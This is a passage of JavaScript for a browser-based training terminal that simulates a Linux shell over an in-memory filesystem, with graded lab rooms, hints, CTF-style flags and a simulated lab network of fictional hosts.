          '<div class="bs-term-out" id="bs-term-out">' +
            '<div class="bs-term-inrow" id="bs-term-inrow">' +
              '<span class="bs-term-liveprompt" id="bs-term-prompt"></span>' +
              '<input type="text" class="bs-term-in" id="bs-term-in" autocomplete="off" autocorrect="off" autocapitalize="off" spellcheck="false" />' +
            '</div>' +
          '</div>' +
        '</div>' +
      '</div>' +
      '<div class="bs-lmod-bg is-hidden" id="bs-lmod-bg">' +
        '<div class="bs-lmod-box">' +
          '<div class="bs-lmod-head"><span>IMPLEMENTED COMMAND MATRIX &amp; LAB VLAN</span><button type="button" class="bs-labs-btn mini" id="bs-lmod-close">CLOSE</button></div>' +
          '<div class="bs-lmod-body" id="bs-lmod-body"></div>' +
        '</div>' +
      '</div>';

    var roomsEl = document.getElementById("bs-lab-rooms");
    var termOut = document.getElementById("bs-term-out"); var inRow = document.getElementById("bs-term-inrow"); var termShell = rootEl.querySelector(".bs-term-shell");
    var termIn  = document.getElementById("bs-term-in");
    var promptEl = document.getElementById("bs-term-prompt");
    var termTitle = document.getElementById("bs-term-title");

    /* Fill command matrix modal */
    var modBody = document.getElementById("bs-lmod-body");
    modBody.innerHTML = CMD_CATALOG.map(function (g) {
      return '<div class="bs-lmod-cat">' + escHtml(g.cat) + '</div><div class="bs-cmd-chips">' +
        g.cmds.map(function (c) { return '<span class="bs-cmd-chip' + (g.net ? ' net' : '') + '">' + escHtml(c) + '</span>'; }).join("") + '</div>';
    }).join("") +
      '<div class="bs-lmod-cat">SIMULATED LAB HOSTS (10.10.10.0/24)</div>' +
      '<div>• <b>10.10.10.1</b> (gateway.lab) — DNS (53/tcp)</div>' +
      '<div>• <b>10.10.10.5</b> (target.lab) — SSH (22), HTTP (80: /, /robots.txt, /s3cr3t-flag.txt, /api/status), NC Banner (9001)</div>' +
      '<div>• <b>10.10.10.20</b> (dev.target.lab) — SSH (22: agent / blackstroke), HTTP (8080)</div>' +
      '<div class="bs-lmod-cat">WHY NETWORK COMMANDS ARE SIMULATED</div>' +
      '<div>Browsers block raw ICMP (ping), raw TCP/UDP scans (nmap/nc), and packet capture (tcpdump) for security. All filesystem/text/pipe/archive/hash commands execute genuinely against the in-memory Virtual Filesystem.</div>';

    document.getElementById("bs-lab-cmdlist").addEventListener("click", function () { document.getElementById("bs-lmod-bg").classList.remove("is-hidden"); });
    document.getElementById("bs-lmod-close").addEventListener("click", function () { document.getElementById("bs-lmod-bg").classList.add("is-hidden"); });
    document.getElementById("bs-lmod-bg").addEventListener("click", function (e) { if (e.target.id === "bs-lmod-bg") e.target.classList.add("is-hidden"); });

    function displayPath() {
      var home = env.HOME || "/home/agent";
      if (cwd === home) return "~";
      if (cwd.indexOf(home + "/") === 0) return "~" + cwd.slice(home.length);
      return cwd;
    }
    function updatePrompt() { var pEl = document.getElementById("bs-term-prompt"); if (pEl) { pEl.innerHTML = "<span class=\"" + (user === "root" ? "bs-tl-err" : "bs-tl-prompt") + "\">" + escHtml(user + "@" + hostName) + "</span>:<span class=\"bs-tl-path\">" + escHtml(displayPath()) + "</span>" + (user === "root" ? "#" : "$") + " "; } var tEl = document.getElementById("bs-term-title"); if (tEl) { tEl.textContent = user + "@" + hostName + " — " + (remoteMode ? "Simulated SSH (" + remoteMode.ip + ")" : "VFS + Lab VLAN (10.10.10.0/24)"); } if (termOut) termOut.scrollTop = termOut.scrollHeight; }
    function clearTerm() { var _o = document.getElementById("bs-term-out"), _r = document.getElementById("bs-term-inrow"); if (!_o) return; while (_o.firstChild && _o.firstChild !== _r) { _o.removeChild(_o.firstChild); } if (_r && _r.parentNode !== _o) { _o.appendChild(_r); } updatePrompt(); _o.scrollTop = _o.scrollHeight; } function printLine(html, cls) {
      var div = document.createElement("div");
      div.className = "bs-tl" + (cls ? " " + cls : "");
      div.innerHTML = html;
      var _r = document.getElementById("bs-term-inrow"); if (_r && _r.parentNode === termOut) termOut.insertBefore(div, _r); else termOut.appendChild(div);
      termOut.scrollTop = termOut.scrollHeight;
    }
    function printText(txt, cls) {
      if (!txt) return;
      var lines = String(txt).replace(/\n$/, "").split("\n");
      lines.forEach(function (ln) { printLine(escHtml(ln), cls); });
    }

    function renderUI() {
      state.xp = calcXP();
      document.getElementById("bs-lab-xp").textContent = "LAB XP: " + state.xp + " / " + totalMaxXP();
      document.getElementById("bs-lab-prereq").textContent = "PREREQ: " + currentLab.prereq;
      document.getElementById("bs-lab-head").textContent = currentLab.title;
      document.getElementById("bs-lab-desc").textContent = currentLab.desc;

      roomsEl.innerHTML = LABS.map(function (l) {
        var d = state.done[l.id] || {};
        var isSb = l.id === "sandbox";
        var finished = l.tasks.length > 0 && l.tasks.every(function (t) { return d[t.id]; });
        var label = isSb ? "&gt;_ FREE SANDBOX" : ((finished ? "&#10003; " : "") + escHtml(l.short));
        return '<button type="button" class="bs-lab-room-btn' + (isSb ? " is-sandbox" : "") + (l.id === currentLab.id ? " is-active" : "") + (finished ? " is-done" : "") + '" data-room="' + escHtml(l.id) + '">' +
          label + '</button>';
      }).join("");

      var taskList = document.getElementById("bs-task-list");
      var dMap = state.done[currentLab.id] || {};
      var doneCnt = 0;
      currentLab.tasks.forEach(function (t) { if (dMap[t.id]) doneCnt++; });
      var pct = currentLab.tasks.length ? Math.round((doneCnt / currentLab.tasks.length) * 100) : 100;
      document.getElementById("bs-lab-pfill").style.width = pct + "%";
      document.getElementById("bs-lab-prog").textContent = currentLab.tasks.length ? ("PROGRESS: " + doneCnt + " / " + currentLab.tasks.length + " (" + pct + "%)") : "FREE PLAY MODE";

      var _labDone = isLabAllDone(currentLab); var _safeTxt = function (v) { return _labDone ? String(v) : maskFlags(v, currentLab); }; taskList.innerHTML = currentLab.tasks.length ? currentLab.tasks.map(function (t, i) {
        var ok = Boolean(dMap[t.id]);
        return '<div class="bs-task-card' + (ok ? " is-done" : "") + '">' +
          '<div class="bs-task-head"><span>' + (i + 1) + '. <span class="bs-task-cmd">' + escHtml(_safeTxt(t.cmd)) + '</span></span>' +
          '<span class="bs-task-status">' + (ok ? "DONE &#10003;" : "PENDING") + '</span></div>' +
          '<div class="bs-task-text">' + escHtml(_safeTxt(t.text)) + '</div>' +
          '<button type="button" class="bs-labs-btn mini" data-hint-btn="' + escHtml(t.id) + '">HINT</button>' +
          '<div class="bs-task-hint" id="bs-hint-' + escHtml(t.id) + '">' + escHtml(_safeTxt(t.hint)) + '</div>' +
        '</div>';
      }).join("") : '<div class="bs-task-card"><div class="bs-task-text">No graded steps here — test any VFS command, pipeline, archive, or simulated network scan against 10.10.10.5 and 10.10.10.20.</div></div>';

      var fBox = document.getElementById("bs-flag-box");
      var fMsg = document.getElementById("bs-flag-msg");
      var fIn  = document.getElementById("bs-flag-in");
      var fBtn = document.getElementById("bs-flag-sub");
      if (currentLab.flag) {
        fBox.style.display = "flex";
        fIn.value = "";
        if (state.flags && state.flags[currentLab.id]) {
          fIn.disabled = false; fBtn.disabled = false;
          fIn.placeholder = "BS{...}"; fBtn.textContent = "VERIFY";
          fMsg.textContent = "FLAG VERIFIED! Room complete."; fMsg.className = "bs-flag-msg ok";
        } else if (isLabAllDone(currentLab)) {
          fIn.disabled = false; fBtn.disabled = false;
          fIn.placeholder = "Paste unlocked BS{...}"; fBtn.textContent = "VERIFY";
          fMsg.textContent = "Flag unlocked! Copy it from the terminal above and verify."; fMsg.className = "bs-flag-msg ok";
        } else {
          fIn.disabled = true; fBtn.disabled = true;
          fIn.placeholder = "LOCKED (" + doneCnt + "/" + currentLab.tasks.length + " tasks done)"; fBtn.textContent = "LOCKED";
          fMsg.textContent = "Complete all " + currentLab.tasks.length + " tasks to unlock this lab's flag."; fMsg.className = "bs-flag-msg";
        }
      } else {
        fBox.style.display = "none";
      }
      updatePrompt();
    }

    function openLab(lab, reset) {
      currentLab = lab;
      state.active = lab.id;
      loadLabFS(lab, reset);
      saveState(state);
      clearTerm();
      printLine("BLACK STROKE LAB TERMINAL — " + escHtml(lab.title), "bs-tl-sys");
      printLine("Type 'ls -la', 'commands', or 'help'. Reset anytime without breaking anything.", "bs-tl-dim");
      if (lab.id === "lab5" || lab.id === "sandbox") {
        printLine("Virtual VLAN ready: 10.10.10.1 (gateway.lab), 10.10.10.5 (target.lab), 10.10.10.20 (dev.target.lab)", "bs-tl-dim");
      }
      if (lab.flag && lab.tasks.length && isLabAllDone(lab) && !(state.flags && state.flags[lab.id])) { printLine("&#9733; ALL " + lab.tasks.length + "/" + lab.tasks.length + " TASKS COMPLETE — FLAG UNLOCKED: " + escHtml(lab.flag), "bs-tl-sys"); }
      renderUI();
      termIn.focus();
    }

    /* ---------- Execute Single Command ---------- */
    function execCmd(cmd, rawArgs, stdin, rawLine) {
      var args = expandGlobs(vfs, cwd, rawArgs);
      function readArgFile(p) {
        var ap = normPath(cwd, p);
        var nd = getNode(vfs, ap, true);
        if (!nd) return { err: cmd + ": " + p + ": No such file or directory" };
        if (nd.type === "dir") return { err: cmd + ": " + p + ": Is a directory" };
        if (!canRead(user, nd)) return { err: cmd + ": " + p + ": Permission denied" };
        return { data: nd.content || "", node: nd, path: ap };
      }
      function ok(s) { return { out: s == null ? "" : String(s), err: "", code: 0 }; }
      function fail(s, code) { return { out: "", err: String(s), code: code || 1 }; }

      /* Alias expansion? handled in execPipeline */
      switch (cmd) {
        case "true": return ok("");
        case "false": return fail("", 1);
        case "clear": clearTerm(); return ok("");
        case "pwd": return ok(cwd + "\n");
        case "whoami": return ok(user + "\n");
        case "hostname":
          if (args[0] === "-I") return ok((remoteMode ? remoteMode.ip : "10.10.10.100 127.0.0.1") + "\n");
          return ok(hostName + "\n");
        case "id": return ok(user === "root" ? "uid=0(root) gid=0(root) groups=0(root)\n" : "uid=1000(agent) gid=1000(agent) groups=1000(agent),27(sudo-sim)\n");
        case "groups": return ok(user === "root" ? "root\n" : "agent sudo-sim\n");
        case "uname": {
          var fl = args.join("");
          if (fl.indexOf("a") >= 0) return ok("Linux " + hostName + " 6.6.0-bs5-virtual #1 SMP x86_64 GNU/Linux\n");
          if (fl.indexOf("r") >= 0) return ok("6.6.0-bs5-virtual\n");
          if (fl.indexOf("m") >= 0) return ok("x86_64\n");
          if (fl.indexOf("n") >= 0) return ok(hostName + "\n");
          return ok("Linux\n");
        }
        case "uptime": return ok(" 11:30:00 up 2:14,  1 user,  load average: 0.08, 0.05, 0.01\n");
        case "date": return ok(new Date().toString() + "\n");
        case "cal": {
          var now = new Date(), y = now.getFullYear(), m = now.getMonth();
          var mName = ["January","February","March","April","May","June","July","August","September","October","November","December"][m];
          var first = new Date(y, m, 1).getDay(), days = new Date(y, m + 1, 0).getDate();
          var hdr = ("   " + mName + " " + y) + "\nSu Mo Tu We Th Fr Sa\n";
          var line = "   ".repeat(first), out = hdr;
          for (var d = 1; d <= days; d++) {
            line += (d < 10 ? " " + d : "" + d) + " ";
            if ((first + d) % 7 === 0) { out += line + "\n"; line = ""; }
          }
          if (line.trim()) out += line + "\n";
          return ok(out);
        }
        case "free": return ok("              total        used        free      shared  buff/cache   available\nMem:           7.8G        1.9G        4.3G        128M        1.6G        5.5G\nSwap:          2.0G          0B        2.0G\n");
        case "df": return ok("Filesystem     Size  Used Avail Use% Mounted on\n/dev/vfs0      128M   12K  128M   1% /\ntmpfs           64M     0   64M   0% /tmp\n");
        case "lscpu": return ok("Architecture:        x86_64\nCPU op-mode(s):      32-bit, 64-bit\nCPU(s):              4 (BlackStroke Virtual)\nModel name:          BS-v5 Sandbox Core\n");
        case "ps": return ok("  PID TTY          TIME CMD\n    1 ?        00:00:01 init\n  412 ?        00:00:00 sshd\n 1042 pts/0    00:00:00 bash\n 1099 pts/0    00:00:00 ps\n");
        case "help": {
          return ok(
            "BlackStroke Lab Shell — Quick Help\n" +
            "\n" +
            "  ls -la        list all files (including hidden dotfiles)\n" +
            "  cd <dir>      change directory  (cd .. to go back)\n" +
            "  cat <file>    read a file\n" +
            "  grep <t> <f>  search text inside a file\n" +
            "  find . -name  locate files by name\n" +
            "  man <cmd>     usage for one command\n" +
            "  commands      list all 65+ built-in commands\n" +
            "  clear         clear terminal screen (Ctrl+L)\n" +
            "\n" +
            "Lab VLAN targets: 10.10.10.1 | 10.10.10.5 | 10.10.10.20\n"
          );
        }
        case "commands": {
          var s = "=== ALL BUILT-IN COMMANDS (65+) ===\n";
          CMD_CATALOG.forEach(function (g) {
            s += "\n" + g.cat + "\n";
            for (var ci = 0; ci < g.cmds.length; ci += 5) {
              var row = g.cmds.slice(ci, ci + 5).map(function (c) { return c.padEnd(13); }).join("");
              s += "  " + row.replace(/\s+$/, "") + "\n";
            }
          });
          s += "\nRun 'man <cmd>' for syntax.\n";
          return ok(s);
        }
        case "man": {
          var mp = args[0];
          if (!mp) return fail("What manual page do you want?");
          return ok((MAN_PAGES[mp] || (mp + ": available in Lab VFS. Try '" + mp + "' or click COMMANDS for overview.")) + "\n");
        }
        case "which":
        case "type": {
          if (!args[0]) return fail(cmd + ": missing operand");
          var target = args[0];
          if (aliases[target]) return ok(target + " is aliased to '" + aliases[target] + "'\n");
          var known = CMD_CATALOG.some(function (g) { return g.cmds.indexOf(target) >= 0; });
          return known ? ok("/usr/bin/" + target + "\n") : fail(cmd + ": " + target + ": not found");
        }
        case "history":
          return ok(history.map(function (h, i) { return String(i + 1).padStart(4) + "  " + h; }).join("\n") + (history.length ? "\n" : ""));
        case "env":
        case "printenv":
          return ok(Object.keys(env).map(function (k) { return k + "=" + env[k]; }).join("\n") + "\n");
        case "export":
          args.forEach(function (a) { var eq = a.indexOf("="); if (eq > 0) env[a.slice(0, eq)] = a.slice(eq + 1); });
          return ok("");
        case "unset": args.forEach(function (a) { delete env[a]; }); return ok("");
        case "alias":
          if (!args.length) return ok(Object.keys(aliases).map(function (k) { return "alias " + k + "='" + aliases[k] + "'"; }).join("\n") + "\n");
          args.forEach(function (a) { var eq = a.indexOf("="); if (eq > 0) aliases[a.slice(0, eq)] = a.slice(eq + 1); });
          return ok("");
        case "unalias": args.forEach(function (a) { delete aliases[a]; }); return ok("");
        case "echo": {
          var nn = false, esc = false, rest = args.slice();
          while (rest.length && /^-[neE]+$/.test(rest[0])) {
            var f = rest.shift();
            if (f.indexOf("n") >= 0) nn = true;
            if (f.indexOf("e") >= 0) esc = true;
          }
          var txt = rest.join(" ");
          if (esc) txt = txt.replace(/\\n/g, "\n").replace(/\\t/g, "\t").replace(/\\x([0-9a-fA-F]{2})/g, function (_, h) { return String.fromCharCode(parseInt(h, 16)); });
          return ok(txt + (nn ? "" : "\n"));
        }
        case "printf": {
          var pt = args.join(" ").replace(/\\n/g, "\n").replace(/\\t/g, "\t");
          return ok(pt);
        }
        case "basename": return ok(((args[0] || "").replace(/\/+$/, "").split("/").pop() || "") + "\n");
        case "dirname": {
          var p0 = (args[0] || ".").replace(/\/+$/, "");
          var ix = p0.lastIndexOf("/");
          return ok((ix < 0 ? "." : (ix === 0 ? "/" : p0.slice(0, ix))) + "\n");
        }
        case "realpath": return ok(normPath(cwd, args[0] || ".") + "\n");
        case "expr": {
          try {
            var ex = args.join(" ").replace(/[^0-9+\-*/()% ]/g, "");
            return ok(String(Function("return (" + ex + ")")()) + "\n");
          } catch (e) { return fail("expr: syntax error"); }
        }
        case "seq": {
          var a = 1, step = 1, b = 1;
          if (args.length === 1) b = parseInt(args[0], 10);
          else if (args.length === 2) { a = parseInt(args[0], 10); b = parseInt(args[1], 10); }
          else if (args.length >= 3) { a = parseInt(args[0], 10); step = parseInt(args[1], 10); b = parseInt(args[2], 10); }
          if (!step || Math.abs((b - a) / step) > 500) return fail("seq: range capped at 500");
          var sq = [];
          for (var i = a; step > 0 ? i <= b : i >= b; i += step) sq.push(i);
          return ok(sq.join("\n") + "\n");
        }
        case "rev": {
          var rv = args.length ? readArgFile(args[0]) : { data: stdin };
          if (rv.err) return fail(rv.err);
          return ok(rv.data.replace(/\n$/, "").split("\n").map(function (l) { return l.split("").reverse().join(""); }).join("\n") + "\n");
        }
        case "paste": {
          if (!args.length) return ok(stdin);
          var cols = [], maxL = 0;
          for (var pi = 0; pi < args.length; pi++) {
            var rf = readArgFile(args[pi]); if (rf.err) return fail(rf.err);
            var arr = rf.data.replace(/\n$/, "").split("\n"); cols.push(arr); if (arr.length > maxL) maxL = arr.length;
          }
          var po = [];
          for (var li = 0; li < maxL; li++) po.push(cols.map(function (c) { return c[li] || ""; }).join("\t"));
          return ok(po.join("\n") + "\n");
        }
        case "cd": {
          var destRaw = args[0] || "~";
          var dest = destRaw === "-" ? prevCwd : normPath(cwd, destRaw);
          var nd = getNode(vfs, dest, true);
          if (!nd) return fail("cd: " + destRaw + ": No such file or directory");
          if (nd.type !== "dir") return fail("cd: " + destRaw + ": Not a directory");
          if (user !== "root" && !((nd.owner === user ? nd.perms >> 6 : nd.perms) & 1)) return fail("cd: " + destRaw + ": Permission denied");
          prevCwd = cwd; cwd = dest; env.PWD = cwd;
          return ok(destRaw === "-" ? dest + "\n" : "");
        }
        case "ls": {
          var showAll = false, longFmt = false, hum = false, rec = false, onlyDir = false, targets = [];
          args.forEach(function (a) {
            if (a[0] === "-" && a.length > 1) {
              if (a.indexOf("a") >= 0 || a.indexOf("A") >= 0) showAll = true;
              if (a.indexOf("l") >= 0) longFmt = true;
              if (a.indexOf("h") >= 0) hum = true;
              if (a.indexOf("R") >= 0) rec = true;
              if (a.indexOf("d") >= 0) onlyDir = true;
            } else targets.push(a);
          });
          if (!targets.length) targets = ["."];
          var outs = [];
          function fmtOne(nm, nd) {
            if (!longFmt) return nd.type === "dir" ? nm + "/" : nm;
            var sz = hum ? humanSize(nodeSize(nd)) : String(nodeSize(nd));
            var tail = nd.type === "link" ? nm + " -> " + nd.target : (nd.type === "dir" ? nm + "/" : nm);
            return fmtPerms(nd) + " 1 " + (nd.owner || "agent").padEnd(5) + " " + (nd.group || "agent").padEnd(5) + " " + sz.padStart(5) + " " + (nd.mtime || "Dec 29 11:00") + " " + tail;
          }
          function dumpDir(absP, label, isSub) {
            var nd = getNode(vfs, absP, !onlyDir);
            if (!nd) { outs.push("ls: cannot access '" + label + "': No such file or directory"); return; }
            if (nd.type !== "dir" || onlyDir) { outs.push(fmtOne(label, nd)); return; }
            if (!canRead(user, nd)) { outs.push("ls: cannot open directory '" + label + "': Permission denied"); return; }
            if (rec || isSub || targets.length > 1) outs.push(label + ":");
            var names = Object.keys(nd.children).sort();
            if (!showAll) names = names.filter(function (n) { return n[0] !== "."; });
            if (showAll) {
              var entries = ["." , ".."].concat(names);
              if (longFmt) outs.push("total " + entries.length);
              entries.forEach(function (nm) {
                var ref = nm === "." ? nd : (nm === ".." ? (getParent(vfs, absP).parent || nd) : nd.children[nm]);
                outs.push(fmtOne(nm, ref));
              });
            } else {
              if (longFmt && names.length) outs.push("total " + names.length);
              if (longFmt) names.forEach(function (nm) { outs.push(fmtOne(nm, nd.children[nm])); });
              else if (names.length) outs.push(names.map(function (nm) { return fmtOne(nm, nd.children[nm]); }).join("  "));
            }
            if (rec) {
              Object.keys(nd.children).sort().forEach(function (nm) {
                if (nm[0] === "." && !showAll) return;
                if (nd.children[nm].type === "dir") {
                  outs.push("");
                  dumpDir(absP === "/" ? "/" + nm : absP + "/" + nm, (label === "." ? "./" : label.replace(/\/$/, "") + "/") + nm, true);
                }
              });
            }
          }
          targets.forEach(function (t) { dumpDir(normPath(cwd, t), t, false); });
          return ok(outs.join("\n") + (outs.length ? "\n" : ""));
        }
        case "tree": {
          var start = normPath(cwd, args[0] || "."), rootN = getNode(vfs, start, true);
          if (!rootN || rootN.type !== "dir") return fail("tree: " + (args[0] || ".") + ": Not a directory");
          var lines = [args[0] || "."], dc = 0, fc = 0;
          function walk(n, pref) {
            var ks = Object.keys(n.children).sort();
            ks.forEach(function (k, i) {
              var last = i === ks.length - 1, ch = n.children[k];
              lines.push(pref + (last ? "└── " : "├── ") + k + (ch.type === "dir" ? "/" : ""));
              if (ch.type === "dir") { dc++; walk(ch, pref + (last ? "    " : "│   ")); } else fc++;
            });
          }
          walk(rootN, "");
          lines.push("", dc + " directories, " + fc + " files");
          return ok(lines.join("\n") + "\n");
        }
        case "mkdir": {
          var pFlag = false, ds = [];
          args.forEach(function (a) { if (a === "-p" || a === "-pv" || a === "-vp") pFlag = true; else ds.push(a); });
          if (!ds.length) return fail("mkdir: missing operand");
          for (var mi2 = 0; mi2 < ds.length; mi2++) {
            var ap = normPath(cwd, ds[mi2]);
            if (pFlag) {
              var segs = ap.slice(1).split("/").filter(Boolean), cur = vfs;
              for (var si = 0; si < segs.length; si++) {
                if (!cur.children[segs[si]]) cur.children[segs[si]] = D({}, 0o755, user);
                else if (cur.children[segs[si]].type !== "dir") return fail("mkdir: cannot create '" + ds[mi2] + "': File exists");
                cur = cur.children[segs[si]];
              }
            } else {
              var pr = getParent(vfs, ap);
              if (!pr.parent || pr.parent.type !== "dir") return fail("mkdir: cannot create directory '" + ds[mi2] + "': No such file or directory");
              if (pr.parent.children[pr.name]) return fail("mkdir: cannot create directory '" + ds[mi2] + "': File exists");
              pr.parent.children[pr.name] = D({}, 0o755, user);
            }
          }
          persistFS(); return ok("");
        }
        case "touch": {
          if (!args.length) return fail("touch: missing file operand");
          for (var ti = 0; ti < args.length; ti++) {
            var tp = normPath(cwd, args[ti]), ex = getNode(vfs, tp, false);
            if (ex) { ex.mtime = "Dec 29 11:33"; continue; }
            var er = writeFileVFS(vfs, user, tp, "", false);
            if (er) return fail("touch: " + args[ti] + ": " + er);
          }
          persistFS(); return ok("");
        }
        case "rm": {
          var rFlag = false, fFlag = false, rms = [];
          args.forEach(function (a) {
            if (a[0] === "-" && a.length > 1) { if (a.indexOf("r") >= 0 || a.indexOf("R") >= 0) rFlag = true; if (a.indexOf("f") >= 0) fFlag = true; }
            else rms.push(a);
          });
          if (!rms.length && !fFlag) return fail("rm: missing operand");
          for (var ri = 0; ri < rms.length; ri++) {
            var rp = normPath(cwd, rms[ri]);
            if (rp === "/") return fail("rm: it is dangerous to operate recursively on '/'");
            var pi2 = getParent(vfs, rp);
            if (!pi2.parent || !pi2.parent.children[pi2.name]) { if (!fFlag) return fail("rm: cannot remove '" + rms[ri] + "': No such file or directory"); continue; }
            var tn = pi2.parent.children[pi2.name];
            if (tn.type === "dir" && !rFlag) return fail("rm: cannot remove '" + rms[ri] + "': Is a directory");
            delete pi2.parent.children[pi2.name];
          }
          persistFS(); return ok("");
        }
        case "rmdir": {
          if (!args.length) return fail("rmdir: missing operand");
          for (var rdi = 0; rdi < args.length; rdi++) {
            var rdp = normPath(cwd, args[rdi]), prd = getParent(vfs, rdp);
            var dn = prd.parent && prd.parent.children[prd.name];
            if (!dn) return fail("rmdir: failed to remove '" + args[rdi] + "': No such file or directory");
            if (dn.type !== "dir") return fail("rmdir: Not a directory");
            if (Object.keys(dn.children).length) return fail("rmdir: Directory not empty");
            delete prd.parent.children[prd.name];
          }
          persistFS(); return ok("");
        }
        case "cp": {
          var recC = false, ca = [];
          args.forEach(function (a) { if (a === "-r" || a === "-R" || a === "-rf" || a === "-a") recC = true; else ca.push(a); });
          if (ca.length < 2) return fail("cp: missing destination file operand");
          var dstRaw = ca.pop(), dstAbs = normPath(cwd, dstRaw), dstNode = getNode(vfs, dstAbs, true);
          for (var ci = 0; ci < ca.length; ci++) {
            var sp = normPath(cwd, ca[ci]), sn = getNode(vfs, sp, true);
            if (!sn) return fail("cp: cannot stat '" + ca[ci] + "': No such file or directory");
            if (sn.type === "dir" && !recC) return fail("cp: -r not specified; omitting directory '" + ca[ci] + "'");
            var destPath = (dstNode && dstNode.type === "dir") ? (dstAbs === "/" ? "/" : dstAbs + "/") + sp.split("/").pop() : dstAbs;
            var pd = getParent(vfs, destPath);
            if (!pd.parent || pd.parent.type !== "dir") return fail("cp: cannot create '" + destPath + "': No such file or directory");
            pd.parent.children[pd.name] = clone(sn);
          }
          persistFS(); return ok("");
        }
        case "mv": {
          if (args.length < 2) return fail("mv: missing destination file operand");
          var mdstRaw = args.pop(), mdstAbs = normPath(cwd, mdstRaw), mdstNode = getNode(vfs, mdstAbs, true);
          for (var mvi = 0; mvi < args.length; mvi++) {
            var msp = normPath(cwd, args[mvi]), msn = getNode(vfs, msp, false);
            if (!msn) return fail("mv: cannot stat '" + args[mvi] + "': No such file or directory");
            var targetP = (mdstNode && mdstNode.type === "dir") ? (mdstAbs === "/" ? "/" : mdstAbs + "/") + msp.split("/").pop() : mdstAbs;
            var pSrc = getParent(vfs, msp), pDst = getParent(vfs, targetP);
            if (!pDst.parent || pDst.parent.type !== "dir") return fail("mv: cannot move to '" + targetP + "': No such directory");
            pDst.parent.children[pDst.name] = msn;
            delete pSrc.parent.children[pSrc.name];
          }
          persistFS(); return ok("");
        }
        case "ln": {
          var sym = args[0] === "-s", la = sym ? args.slice(1) : args;
          if (la.length < 2) return fail("ln: missing destination");
          var lp = normPath(cwd, la[1]), lpar = getParent(vfs, lp);
          if (!lpar.parent) return fail("ln: invalid destination");
          if (sym) lpar.parent.children[lpar.name] = L(la[0], user);
          else {
            var srcL = getNode(vfs, normPath(cwd, la[0]), true);
            if (!srcL) return fail("ln: target not found");
            lpar.parent.children[lpar.name] = clone(srcL);
          }
          persistFS(); return ok("");
        }
        case "chmod": {
          if (args.length < 2) return fail("chmod: missing operand");
          var mode = args[0], files = args.slice(1);
          for (var chi = 0; chi < files.length; chi++) {
            var cn = getNode(vfs, normPath(cwd, files[chi]), true);
            if (!cn) return fail("chmod: cannot access '" + files[chi] + "': No such file or directory");
            var np = parseChmod(cn.perms, mode);
            if (np == null) return fail("chmod: invalid mode: '" + mode + "'");
            cn.perms = np;
          }
          persistFS(); return ok("");
        }
        case "chown": {
          if (args.length < 2) return fail("chown: missing operand");
          if (user !== "root") return fail("chown: operation not permitted (simulated non-root)");
          var own = args[0].split(":")[0], cnd = getNode(vfs, normPath(cwd, args[1]), true);
          if (!cnd) return fail("chown: cannot access '" + args[1] + "'");
          cnd.owner = own; persistFS(); return ok("");
        }
        case "stat": {
          if (!args[0]) return fail("stat: missing operand");
          var stn = getNode(vfs, normPath(cwd, args[0]), false);
          if (!stn) return fail("stat: cannot stat '" + args[0] + "': No such file or directory");
          return ok("  File: " + args[0] + "\n  Size: " + nodeSize(stn) + "\tType: " + stn.type + "\nAccess: (0" + (stn.perms || 0o644).toString(8) + "/" + fmtPerms(stn) + ")  Owner: " + (stn.owner || "agent") + "\nModify: " + (stn.mtime || "Dec 29 11:00") + "\n");
        }
        case "file": {
          if (!args[0]) return fail("file: missing operand");
          var fn = getNode(vfs, normPath(cwd, args[0]), true);
          if (!fn) return fail(args[0] + ": cannot open (No such file or directory)");
          if (fn.type === "dir") return ok(args[0] + ": directory\n");
          if (fn.content && fn.content.indexOf("BSVFS-TAR-v1") === 0) return ok(args[0] + ": POSIX tar archive (Virtual VFS)\n");
          if (fn.content && fn.content.indexOf("#!/") === 0) return ok(args[0] + ": shell script, ASCII text executable\n");
          return ok(args[0] + ": ASCII text\n");
        }
        case "du": {
          var dp = normPath(cwd, args.filter(function (x) { return x[0] !== "-"; })[0] || ".");
          var dnd = getNode(vfs, dp, true);
          if (!dnd) return fail("du: cannot access '" + dp + "'");
          function sumSz(n) { if (n.type !== "dir") return nodeSize(n); var s = 0; Object.keys(n.children).forEach(function (k) { s += sumSz(n.children[k]); }); return s; }
          return ok(humanSize(sumSz(dnd)) + "\t" + dp + "\n");
        }
        case "cat":
        case "less":
        case "more": {
          var num = false, fls = [];
          args.forEach(function (a) { if (a === "-n") num = true; else fls.push(a); });
          var outC = "";
          if (!fls.length) outC = stdin;
          else {
            for (var cti = 0; cti < fls.length; cti++) {
              var r = readArgFile(fls[cti]); if (r.err) return fail(r.err);
              outC += r.data;
            }
          }
          if (num) outC = outC.replace(/\n$/, "").split("\n").map(function (l, i) { return String(i + 1).padStart(6) + "\t" + l; }).join("\n") + "\n";
          return ok(outC);
        }
        case "tac": {
          var tc = args.length ? readArgFile(args[0]) : { data: stdin };
          if (tc.err) return fail(tc.err);
          return ok(tc.data.replace(/\n$/, "").split("\n").reverse().join("\n") + "\n");
        }
        case "nl": {
          var nld = args.length ? readArgFile(args[0]) : { data: stdin };
          if (nld.err) return fail(nld.err);
          return ok(nld.data.replace(/\n$/, "").split("\n").map(function (l, i) { return String(i + 1).padStart(6) + "\t" + l; }).join("\n") + "\n");
        }
        case "head":
        case "tail": {
          var nLines = 10, fht = [];
          for (var hi = 0; hi < args.length; hi++) {
            if (args[hi] === "-n" && args[hi + 1]) { nLines = parseInt(args[++hi], 10) || 10; }
            else if (/^-\d+$/.test(args[hi])) nLines = parseInt(args[hi].slice(1), 10) || 10;
            else fht.push(args[hi]);
          }
          var hd = fht.length ? readArgFile(fht[0]) : { data: stdin };
          if (hd.err) return fail(hd.err);
          var arr = hd.data.replace(/\n$/, "").split("\n");
          var sl = cmd === "head" ? arr.slice(0, nLines) : arr.slice(Math.max(0, arr.length - nLines));
          return ok(sl.join("\n") + "\n");
        }
        case "wc": {
          var wL = false, wW = false, wC = false, wFiles = [];
          args.forEach(function (a) {
            if (a[0] === "-" && a.length > 1) { if (a.indexOf("l") >= 0) wL = true; if (a.indexOf("w") >= 0) wW = true; if (a.indexOf("c") >= 0) wC = true; }
            else wFiles.push(a);
          });
          var wd = wFiles.length ? readArgFile(wFiles[0]) : { data: stdin };
          if (wd.err) return fail(wd.err);
          var lCnt = wd.data ? (wd.data.match(/\n/g) || []).length + (wd.data.endsWith("\n") ? 0 : 1) : 0;
          var wCnt = wd.data.trim() ? wd.data.trim().split(/\s+/).length : 0;
          var cCnt = wd.data.length;
